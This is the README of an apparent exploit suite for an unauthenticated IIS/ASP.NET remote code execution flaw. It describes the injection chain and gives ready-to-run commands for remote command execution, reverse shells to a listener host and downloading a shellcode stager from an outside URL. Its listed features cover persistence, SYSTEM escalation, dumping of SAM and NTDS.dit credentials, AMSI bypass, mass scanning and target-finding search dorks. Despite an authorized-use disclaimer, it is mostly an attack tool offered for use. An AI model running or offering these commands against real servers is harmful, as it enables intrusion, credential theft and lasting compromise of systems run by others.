# NemesIIS-Ultima
CVE-2026-142748 — unauthenticated RCE in IIS + ASP.NET Framework via VB.NET injection into #ExternalSource. Single GET request.

*CVE-2026-142748 — Unauthenticated RCE in IIS + ASP.NET Framework**

[![Python](https://img.shields.io/badge/python-3.7%2B-blue.svg)](https://www.python.org/)
[![License](https://img.shields.io/badge/license-MIT-green.svg)](LICENSE)
[![CVE](https://img.shields.io/badge/CVE-2026--142748-critical-red.svg)](https://nvd.nist.gov/vuln/detail/CVE-2026-142748)
[![CVSS](https://img.shields.io/badge/CVSS-9.8-red.svg)](#vulnerability)

Full exploit suite for CVE-2026-142748. Single GET request injects VB.NET into the `#ExternalSource` filename of a DCS-compressed WinSxS page. Injected `Shared Sub New` runs at compile time, before ASP.NET raises its `leading ..` exception.

Three-gadget chain, one dependency, stdlib only.

---

## Vulnerability

| Field | Value |
|---|---|
| **CVE** | CVE-2026-142748 |
| **CVSS** | 9.8 (Critical) |
| **Component** | Microsoft IIS + .NET Framework |
| **Authentication** | None required |
| **User interaction** | None |
| **Impact** | Remote code execution as IIS apppool identity |

**Affected:** Windows Server 2012 / 2012 R2 / 2016 / 2019 / 2022 / 2025 and Windows 10 / 11 running .NET Framework 3.5 or 4.6.2 through 4.8.1.

**Fixed:** December 2026 .NET Framework cumulative update.

### Chain summary


Gadget A .NET legacy path handling treats "..." as ".." when the path
exceeds 259 chars (FileUtil.IsSuspiciousPhysicalPath weak branch)

Gadget B aspnet_filter.dll cookieless-session savedQuery pointer dangling:
after "/..?" content is counted into PathInfo, smuggling "\..\.."
while Request.Path normalizes to "/"

Gadget C VBCodeGenerator.GenerateLinePragmaStart() does not escape
filenames — a Unicode right quote U+201D closes the VB string
early and the injected code compiles



The injected `Shared Sub New` runs before the `leading ..` exception is raised. One request, one shot.

---

## Features

- **Auto technique negotiation** — `universal`, `page-cookieless`, `page`
- **Command execution** — `exec`, `shell`, `rev`, `bind`, `run`
- **File transfer** — chunked upload, base64 download
- **Persist** — schtasks / reg / minute
- **Privilege escalation** — GodPotato / SweetPotato
- **Loot** — SAM / SYSTEM / SECURITY / NTDS.dit
- **Mass scan** — threaded, JSON output
- **Patch audit** — pre-fix vs post-fix detection
- **Proxy chain** — HTTP CONNECT, SOCKS5, Tor
- **WMI execution** — escapes IIS job object
- **Shellcode loader** — inline and file-based, with keepalive
- **AMSI bypass** — applied to PS reverse shells
- **Session cache** — remembers per target
- **No external dependencies**

---

## Requirements

- Python 3.7+
- Network access to the target
- A listener for `rev` / `escalate`

---

## Installation

```bash
git clone https://github.com/MrDreamReal/NemesIIS-Ultima.git
cd NemesIIS-Ultima
chmod +x nemesiis_ultima.py
python3 nemesiis_ultima.py --help



Quick start

# 1. Confirm the target is vulnerable
python3 nemesiis_ultima.py check -t http://192.168.100.60

# 2. Run one command
python3 nemesiis_ultima.py exec -t http://192.168.100.60 -c "whoami /all"

# 3. Interactive shell
python3 nemesiis_ultima.py shell -t http://192.168.100.60 --shell-type ps

# 4. Reverse shell
python3 nemesiis_ultima.py rev -t http://192.168.100.60 -L 192.168.100.12 -P 20099

# 5. Upload + execute a loader
python3 nemesiis_ultima.py run -t http://192.168.100.60 -f loader.exe

# 6. Upload + execute shellcode (URL download, WMI spawn)
python3 nemesiis_ultima.py run -t http://192.168.100.60 -f stager.bin \
    --method shellcode --stager-url http://192.168.100.12:9090/stager.bin


```

AUTHORIZED USE ONLY

This software is provided for authorized security testing only. Use against
systems you own or have written authorization to test. Unauthorized use
against third-party systems is illegal in most jurisdictions, including
under the US Computer Fraud and Abuse Act (CFAA), UK Computer Misuse Act,
and equivalent laws worldwide.

By using this software, you accept full responsibility for ensuring you
have the legal authorization to test the target system.



Subcommands
Subcommand	Purpose
check	Detect only
exec	Run one command
shell	Interactive loop
run	Upload + execute a binary
rev	Reverse shell
bind	Bind shell
recon	One-shot enumeration
upload	Chunked file upload
download	Base64 file download
persist	Scheduled task / registry
escalate	GodPotato → SYSTEM
loot	SAM / SYSTEM / SECURITY / NTDS.dit
audit	Patch level detection
scan	Mass scan
Search queries

See SEARCH_QUERIES.md for Shodan, FOFA, Censys, ZoomEye, Google dorks, and nuclei.
Authorized use

This tool is for authorized security testing only. Use it against systems you own or have written authorization to test. Unauthorized use against third-party systems is illegal under the CFAA, UK CMA, and equivalent laws worldwide.

You are responsible for ensuring you have authorization before using this tool against any system.
Credits

    Searchlight Cyber — vulnerability chain analysis

    dinosn — original PoC

    AabyssZG — WinSxS path table

License

MIT — see LICENSE
